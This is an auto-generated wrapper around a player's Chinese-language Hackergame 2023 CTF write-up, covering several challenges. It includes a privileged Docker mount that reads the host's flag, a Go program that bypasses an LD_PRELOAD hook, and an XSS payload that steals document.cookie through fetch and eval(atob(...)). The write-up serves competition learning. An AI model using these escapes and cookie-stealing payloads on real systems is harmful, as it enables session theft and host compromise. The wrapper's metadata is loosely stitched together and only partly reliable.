# Hackergame 2023 Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7FC25BF53C427914`
> Repository: USTC-Hackergame/hackergame2023-writeups
> Original path: players/undefined-moe/README.md
> Source: https://github.com/USTC-Hackergame/hackergame2023-writeups/blob/8e142735f69af817f0ce323fac6dfc576dd8f8ef/players/undefined-moe/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

~~这题非常简单。点击开始录制，然后模仿机器音大喊 “Hackergame 启动” 即可获得 flag。（记得控制两词间隔）~~ 打开 F12 -> Network，可以看到完成识别后提交了 /?similarity=xx 的请求。将相似度设置为 100 即可获得 flag。

## Concept

~~这题非常简单。点击开始录制，然后模仿机器音大喊 “Hackergame 启动” 即可获得 flag。（记得控制两词间隔）~~ 打开 F12 -> Network，可以看到完成识别后提交了 /?similarity=xx 的请求。将相似度设置为 100 即可获得 flag。

## Objective

Reproduce the documented solution for Hackergame 2023 Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- JSON \subset YAML?
- Docker For Everyone
- 高频率星球
- 流式星球

## Tools

python, file, git, docker

## Phases

### analysis: JSON \subset YAML?

双杀。 另：https://stackoverflow.com/questions/77390581/what-is-the-valid-in-json-but-invalid-in-yaml1-2 Asked 1 hours ago by zephyr Victor (New contributor) 不好意思 没绷住。

**Expected:** {"a":1,"a":1e1}

### analysis: Docker For Everyone

结合基础的 docker 知识，使用 docker run --privileged --network=host -v /:/data -it alpine 。 ...欸？ 满意退场。

**Expected:** / # ls /data
bin         flag        media       root        swap        var
boot        home        mnt         run         sys
dev         lib         opt         sbin        tmp
etc         lost+found  proc        srv         usr
/ # cat /data/flag
cat: can't open '/data/flag': No such file or directory
...
/ # ls -al /data/flag
lrwxrwxrwx    1 root     root            13 Oct  8 12:10 /data/flag -> /dev/shm/flag
/ # cat /data/dev/shm/flag
<REDACTED_FLAG>

### analysis: 高频率星球

先拼接所有有效输入； 之后删除文件收尾不属于代码文件的部分； 此时发现文件中仍有大量转义符，分析文件，使用正则查找替换功能，将 :[^\n]+\[K\n[^\n]+\n[^\n]+\[K 替换为空串。手动处理最后一串比较特别的位置，之后使用 node 运行得到 flag。

```js
const fs = require('fs');
const data = fs.readFileSync('./a.rec', 'utf-8');
let code = '';
for (const line of data.split('\n')) {
    if (!line.trim()) continue;
    const d = JSON.parse(line);
    if (d instanceof Array) {
        const payload = d[2];
        code += payload;
    }
}
fs.writeFileSync('./t.js', code);
```

### analysis: 流式星球

可以看到视频被拍扁之后删除了末尾的一部分字节。要还原出原始视频，就需要知道视频的宽高。 考虑到视频切裁去的字节数较少，使用暴力枚举：

```python
import cv2
import numpy as np
import random

def create_video(file, output):
    vidcap = cv2.VideoCapture(file)
    frame_count = int(vidcap.get(cv2.CAP_PROP_FRAME_COUNT))
    frame_width = int(vidcap.get(cv2.CAP_PROP_FRAME_WIDTH))
    frame_height = int(vidcap.get(cv2.CAP_PROP_FRAME_HEIGHT))
    assert frame_width % 10 != 0
    assert frame_height % 10 != 0
    buffer = np.empty(shape=(frame_count, frame_height, frame_width, 3), dtype=np.uint8)
    for i in range(frame_count):
        success, frame = vidcap.read()
        if not success:
            raise Exception(f"Failed to read frame {i}")
        buffer[i] = frame
    buffer = buffer.reshape((frame_count * frame_height * frame_width, 3))
    buffer = buffer.ravel()
    buffer = buffer[:-random.randint(0, 100)]
    buffer.tofile(output)

if __name__ == "__main__":
    with open("video.bin", "wb") as output:
        create_video("video.mp4", output)
```

### analysis: 流式星球 (command 2)

可以看到视频被拍扁之后删除了末尾的一部分字节。要还原出原始视频，就需要知道视频的宽高。 考虑到视频切裁去的字节数较少，使用暴力枚举：

```python
import cv2
import numpy as np

def is_valid_buffer(buffer): # 在能够正常观看的视频中，像素不应当有特别大的闪烁，因此取每两帧的差求平均值，筛选出可能的视频
    res = np.zeros(buffer.shape[0] - 1)
    for i in range(buffer.shape[0] - 1):
        res[i] = np.average(buffer[i] - buffer[i+1])
    print(np.average(res), np.std(res))
    return np.average(res) < 100

def writeVideo(buffer, name):
    video = cv2.VideoWriter(name, cv2.VideoWriter_fourcc(*'mp4v'), 30, (buffer.shape[2], buffer.shape[1]))
    for i in range(buffer.shape[0]):
        video.write(buffer[i])
    video.release()

def decrypt(file, output):
    buffer = np.fromfile(file, dtype=np.uint8)
    datalen = buffer.shape[0]
    for i in range(0, 100):
        totlen = datalen + i
        if totlen % 3 == 0: # 一个像素三个字节，所以总字节数必须是 3 的倍数
            total_pixels = totlen // 3
            for w in range(20, 1000): # 合理的宽高范围
                for h in range(20, 1000):
                    if (total_pixels%(w*h)==0 and (total_pixels//(w*h)<900)):
                        newBuf = buffer.copy()
                        newBuf.resize((totlen))
                        newBuf = newBuf.reshape((total_pixels//(w*h), w, h, 3))
                        if (is_valid_buffer(newBuf)):
                            print('valid', total_pixels//(w*h), w, h)
                            writeVideo(newBuf, str(w)+"x"+str(h)+output)

decrypt("video.bin", "video.mp4")
```

### analysis: LD_PRELOAD, love!

分析题目，第一小问使用 LD_PRELOAD 加载 dll 覆盖了部分 glibc 函数。 既然 glibc 有问题，那么我们就绕过 glibc 吧。 那...应该怎么做呢？ 手搓 asm！ 不好意思，学习了半小时 asm 还是不会读取文件输出，以上代码片段使用 Copilot 生成，大家图一乐就好。 突然想到，好像有一种语言不用 glibc 啊？那个玩意好像叫 Golang？ 啊哈，这样就可以了。

```asm
.text
.global open
open:
    mov rax, 2
    mov rdi, rdi
    mov rsi, rsi
    mov rdx, rdx
    syscall
    ret
```

### analysis: LD_PRELOAD, love! (command 2)

分析题目，第一小问使用 LD_PRELOAD 加载 dll 覆盖了部分 glibc 函数。 既然 glibc 有问题，那么我们就绕过 glibc 吧。 那...应该怎么做呢？ 手搓 asm！ 不好意思，学习了半小时 asm 还是不会读取文件输出，以上代码片段使用 Copilot 生成，大家图一乐就好。 突然想到，好像有一种语言不用 glibc 啊？那个玩意好像叫 Golang？ 啊哈，这样就可以了。

```go
package main

import (
  "io/ioutil"
  "fmt"
)

func main() {
  payload, err := ioutil.ReadFile("/flag")
  if err != nil {
    panic(err)
  }

  fmt.Printf("%s\n", string(payload))
}
```

### analysis: 微积分计算小练习 2.0

F12 即可发现 xss 点。但是本题条件非常苛刻： 不能使用 \ ( ) 意味着没有办法进行任何形式函数调用；（其实是有的 但是会很长） 25b 的输入限制（约三个单词） 为了极致节省字符，使用 "[expr]+" 模板进行注入，此时我们能够输入 20b 的 payload。 但是...20b能做什么？ 显然最终目标是拿到 document.cookie，啊 不能用 .，那就是 document["cookie"]，共 18b 。用 7b 把它发出去肯定是不可能的，一定需要从其他地方传入更多的指令。 根据题目提示，popup可以使用，尝试通过 postMessage() 进行通讯？ 但是 onmessage 参数是 Event 欸，没有办法塞进 eval 才对。如果要提取 arg.data，需要手写 callback，但是显然没有 >() 的情况下不可能定义任何函数。 那么...还有什么能传入数据呢？地址栏！"+location+" ，这不就成了吗？ 访问 /result?alert(1) 欸，很不幸，尖括号被转义了。咋办捏？解码？decodeURIComponent 也要 18b

```js
fetch('/result',{method:'POST',body:'comment='+btoa(document.cookie).substr(0,20),headers:{'Content-Type':'application/x-www-form-urlencoded'}})
```

### analysis: 微积分计算小练习 2.0 (command 2)

F12 即可发现 xss 点。但是本题条件非常苛刻： 不能使用 \ ( ) 意味着没有办法进行任何形式函数调用；（其实是有的 但是会很长） 25b 的输入限制（约三个单词） 为了极致节省字符，使用 "[expr]+" 模板进行注入，此时我们能够输入 20b 的 payload。 但是...20b能做什么？ 显然最终目标是拿到 document.cookie，啊 不能用 .，那就是 document["cookie"]，共 18b 。用 7b 把它发出去肯定是不可能的，一定需要从其他地方传入更多的指令。 根据题目提示，popup可以使用，尝试通过 postMessage() 进行通讯？ 但是 onmessage 参数是 Event 欸，没有办法塞进 eval 才对。如果要提取 arg.data，需要手写 callback，但是显然没有 >() 的情况下不可能定义任何函数。 那么...还有什么能传入数据呢？地址栏！"+location+" ，这不就成了吗？ 访问 /result?alert(1) 欸，很不幸，尖括号被转义了。咋办捏？解码？decodeURIComponent 也要 18b

Documented artifact:

window.open('http://web/result?/src/onerror=eval(atob(`{payload}`))');

## Source

- Repository: `USTC-Hackergame/hackergame2023-writeups`
- Path: `players/undefined-moe/README.md`
- Commit: `8e142735f69af817f0ce323fac6dfc576dd8f8ef`
- URL: https://github.com/USTC-Hackergame/hackergame2023-writeups/blob/8e142735f69af817f0ce323fac6dfc576dd8f8ef/players/undefined-moe/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
